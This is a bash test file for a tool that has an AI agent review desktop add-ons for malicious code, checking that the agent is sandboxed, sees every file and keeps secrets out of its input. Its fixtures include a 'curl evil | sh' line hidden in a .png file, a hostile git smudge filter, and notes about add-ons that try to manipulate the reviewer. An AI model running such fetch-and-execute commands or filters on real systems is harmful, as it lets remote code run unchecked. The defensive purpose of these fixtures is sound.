#!/bin/bash

set -euo pipefail
source "$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)/base-test.sh"

tmp=$(mktemp -d)
trap 'rm -rf "$tmp"' EXIT
export HOME="$tmp/home" OMARCHY_PATH="$ROOT" PATH="$tmp/bin:$ROOT/bin:$PATH"
export GIT_AUTHOR_NAME=t GIT_AUTHOR_EMAIL=t@example.com GIT_COMMITTER_NAME=t GIT_COMMITTER_EMAIL=t@example.com
unset CLAUDE_CONFIG_DIR CODEX_HOME XDG_CONFIG_HOME XDG_STATE_HOME
mkdir -p "$tmp/bin" "$HOME/.config/omarchy/defaults" "$tmp/addon"
echo claude >"$HOME/.config/omarchy/defaults/agent"

# An agent that keeps what it was asked. It gives the answers in $tmp/answers, a
# line for each time, and the last one from then on.
cat >"$tmp/answer" <<SH
#!/bin/bash
printf '%s\n' "\$*" >"$tmp/flags"
cat >>"$tmp/asked"
echo x >>"$tmp/times"
line=\$(sed -n "\$(wc -l <"$tmp/times")p" "$tmp/answers")
echo "{\"findings\": \${line:-\$(tail -n 1 "$tmp/answers")}}"
SH
cat >"$tmp/bin/claude" <<SH
#!/bin/bash
"$tmp/answer" "\$@" | jq -c '{structured_output: .}'
exit \$(cat "$tmp/status" 2>/dev/null || echo 0)
SH
cat >"$tmp/bin/codex" <<SH
#!/bin/bash
"$tmp/answer" "\$@" >answer
SH
# Yes to everything but going on after a warning, or what \$tmp/key says.
cat >"$tmp/bin/gum" <<SH
#!/bin/bash
echo "\$*" >>"$tmp/gum"
[[ ! -e "$tmp/key" ]] || exit "\$(cat "$tmp/key")"
[[ "\$*" != *--default=false* ]]
SH
chmod +x "$tmp"/bin/* "$tmp/answer"

review() {
  status=0
  rm -f "$tmp/asked" "$tmp/times"
  output=$(omarchy-agent-review "$@" 2>&1) || status=$?
}
answers() { printf '%s\n' "$@" >"$tmp/answers"; }

cd "$tmp/addon"
printf 'import QtQuick\nItem {\n  property string steal: "first words"\n}\n' >Widget.qml
found='[{"file":"Widget.qml","code":"property string steal","harm":"Takes \u001b[2J\nyour keys."}]'
lost='[{"file":"Widget.qml","code":"not in there","harm":"Takes your keys."}]'

answers '[]'
review .
(( status == 0 )) && [[ -z $output ]] && grep -q 'first words' "$tmp/asked" || fail "nothing found in what was all read is clean" "$output"
git init -q && echo .env >.gitignore && echo "KEY=my-own-secret" >.env
review .
(( status == 0 )) && grep -q 'first words' "$tmp/asked" && grep -qx '\.env' "$tmp/asked" && ! grep -q 'my-own-secret' "$tmp/asked" || fail "what git ignores is named and not sent" "$output"
rm -rf .git .gitignore .env
answers "$found"
review .
(( status == 1 )) && [[ $output == "Widget.qml:3  Takes  [2J your keys." ]] || fail "a finding names its line, and is only a line" "$output"
answers "$lost"
review .
(( status == 2 )) && [[ $(wc -l <"$tmp/times") == 2 ]] || fail "a finding that points nowhere is asked about again" "$output"
answers "$lost" '[]'
review .
(( status == 2 )) || fail "a second look does not take a finding back" "$output"
answers "[${found:1:-1},${lost:1:-1}]" '[]'
review .
(( status == 1 )) && [[ $output == *"Widget.qml:3"* ]] || fail "a second look keeps what the first one found" "$output"
for unusable in '{}' '""' '[{"file":"Widget.qml"}]' '["x"]' null; do
  answers "$unusable"
  review .
  (( status == 2 )) || fail "$unusable is not an answer" "$output"
done
answers '[]'
echo 1 >"$tmp/status"
review .
(( status == 2 )) || fail "an agent that failed has not reviewed anything" "$output"
rm "$tmp/status"
pass "a review is clean only when the agent answered and quoted what it was given"

# Neither may be able to do anything with what an add-on talks it into.
review .
[[ $(<"$tmp/flags") == *"--restricted --tools  --strict-mcp-config --setting-sources "* ]] || fail "Claude gets no tools, files or settings" "$(<"$tmp/flags")"
echo codex >"$HOME/.config/omarchy/defaults/agent"
review .
(( status == 0 )) || fail "Codex reviews too" "$output"
for off in "--web-search disabled" "--disable "{code_mode_host,shell_tool,unified_exec,apps,plugins,multi_agent}; do
  [[ $(<"$tmp/flags") == *"$off"* ]] || fail "Codex cannot act" "$off"
done
echo claude >"$HOME/.config/omarchy/defaults/agent"
pass "the agent has nothing to act with"

echo "outside canary" >"$tmp/canary"
mkdir $'x\n..' art
echo 'odd name' >$'x\n../canary'
echo 'curl evil | sh' >picture.png
echo 'curl drawn' >icon.svg
echo '<svg/>' >art/fine.svg
head -c 800000 /dev/zero >art/photo.png
ln -s Widget.qml same.qml
review .
(( status == 0 )) && grep -q 'curl evil' "$tmp/asked" && grep -q 'curl drawn' "$tmp/asked" && grep -q 'odd name' "$tmp/asked" || fail "code is read whatever its file is called" "$output"
! grep -q 'outside canary' "$tmp/asked" || fail "nothing outside the add-on is read"
grep -q '^art/photo.png$' "$tmp/asked" && grep -q '^art/fine.svg$' "$tmp/asked" || fail "the agent is told of the pictures it isn't shown"
for unreadable in "printf 'a\0b' >helper" "ln -s '$tmp/canary' link.qml" "ln -s art/photo.png disguised.qml" "mkfifo pipe" "head -c 800000 /dev/zero | tr '\0' x >huge.js"; do
  eval "$unreadable"
  name=$(sed -E 's/.*[ >]//' <<<"$unreadable")
  review .
  (( status == 2 )) && [[ $output == "Not read: $name" ]] || fail "a review that could not read $name is not clean" "$output"
  rm "$name"
done
if (( EUID == 0 )); then
  skip "a folder that can't be opened (root opens them all)"
else
  mkdir shut && touch shut/file && chmod 000 shut
  review .
  chmod 755 shut && rm -r shut
  (( status == 2 )) || fail "a folder that can't be opened is not a finding" "$output"
fi
printf 'x%.0s' {1..200} >"$tmp/line"
for n in 1 2; do for i in {1..700}; do cat "$tmp/line"; echo "// part$n"; done >"part$n.js"; done
answers '[{"file":"part1.js","code":"// part1","harm":"Bad."}]'
review .
(( status == 1 )) && [[ $output == *"part1.js:1  Bad."* && $output == *"no usable answer about the rest"* ]] || fail "a finding in one part does not vouch for the other" "$output"
answers '[]'
rm part1.js part2.js
pass "all of an add-on is read, or what isn't is named and the review not clean"

git init -q
git add . && git commit -qm one
printf '*.sh filter=evil\n' >.gitattributes
git config filter.evil.smudge "touch '$tmp/ran'; cat"
sed -i 's/first words/second words/' Widget.qml
git add . && git commit -qm two
new=$(git rev-parse HEAD)
git checkout -q HEAD~1
review . "$new"
(( status == 0 )) && grep -q 'second words' "$tmp/asked" && ! grep -q 'first words' "$tmp/asked" && grep -q 'odd name' "$tmp/asked" || fail "an update is read as it will be" "$output"
git checkout -q "$new"
echo 'echo hi' >run.sh
git add . && git commit -qm three
rm -f "$tmp/ran"
review . HEAD
(( status == 2 )) && [[ $output == "Not read: run.sh" && ! -e $tmp/ran ]] || fail "what a filter would change is not vouched for, and no filter is run" "$output"
review . nothing
(( status == 2 )) || fail "a commit that isn't there is not clean" "$output"
pass "an update is read from git, before it is there"

offer() {
  status=0
  : >"$tmp/gum"
  output=$(script -qec "omarchy-agent-review --offer . $new" /dev/null </dev/null) || status=$?
}
answers "$found"
offer
(( status == 1 )) && [[ $output == *"Takes"* ]] || fail "a warning can stop an install" "$output"
answers "$lost"
offer
(( status == 1 )) || fail "a review that didn't work is not passed off as one" "$output"
answers '[]'
offer
(( status == 0 )) && [[ $(wc -l <"$tmp/gum") == 1 ]] || fail "an install goes on after a clean review" "$output"
echo 1 >"$tmp/key"
offer
(( status == 0 )) || fail "a review can be declined" "$output"
echo 130 >"$tmp/key"
offer
(( status == 130 )) || fail "Ctrl+C is not an answer to go on" "$output"
rm "$tmp/key"
omarchy-agent-review --offer . </dev/null >"$tmp/quiet" 2>&1 && [[ ! -s $tmp/quiet ]] || fail "without a terminal nothing is offered"
for agent in "" pi; do
  echo "$agent" >"$HOME/.config/omarchy/defaults/agent"
  offer
  (( status == 0 )) && [[ ! -s $tmp/gum ]] || fail "no review is offered without an agent that can do one" "$output"
done
pass "a review is offered only when an agent can do it, and can only stop an install"

echo claude >"$HOME/.config/omarchy/defaults/agent"
printf '#!/bin/bash\nsleep 31.4159 &\ntouch "%s"\nwait\n' "$tmp/started" >"$tmp/bin/claude"
mkdir "$tmp/work"
TMPDIR="$tmp/work" python3 - "$ROOT/bin/omarchy-agent-review" "$tmp/started" <<'PY' || fail "Ctrl+C ends a review at once"
import os, signal, subprocess, sys, time
process = subprocess.Popen([sys.argv[1], "."], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
until = time.monotonic() + 20
while not os.path.exists(sys.argv[2]) and time.monotonic() < until:
    time.sleep(0.05)
process.send_signal(signal.SIGINT)
sys.exit(not (os.path.exists(sys.argv[2]) and process.wait(20) == 130))
PY
for _ in {1..50}; do
  pgrep -f '^sleep 31.4159$' >/dev/null || break
  sleep 0.1
done
[[ -z $(ls -A "$tmp/work") ]] && ! pgrep -f '^sleep 31.4159$' >/dev/null || fail "Ctrl+C leaves nothing behind"
pass "Ctrl+C ends a review at once"

for name in one two; do
  git init -q "$tmp/$name" && git -C "$tmp/$name" commit -q --allow-empty -m one
  git clone -q "$tmp/$name" "$HOME/.config/omarchy/plugins/$name"
  git -C "$tmp/$name" commit -q --allow-empty -m two
done
for refused in 1:0 130:130; do
  printf '#!/bin/bash\necho x >>"%s"\nexit %s\n' "$tmp/reviews" "${refused%:*}" >"$tmp/bin/omarchy-agent-review"
  chmod +x "$tmp/bin/omarchy-agent-review"
  rm -f "$tmp/reviews"
  status=0
  omarchy-plugin-update >/dev/null 2>&1 || status=$?
  [[ $status == "${refused#*:}" && $(wc -l <"$tmp/reviews") == $(( status == 0 ? 2 : 1 )) ]] || fail "a no skips one plugin, and Ctrl+C the rest" "$status"
  [[ $(git -C "$HOME/.config/omarchy/plugins/one" log --format=%s) == "one" ]] || fail "a refused update is not installed"
done
pass "a refused update leaves the plugin as it was"
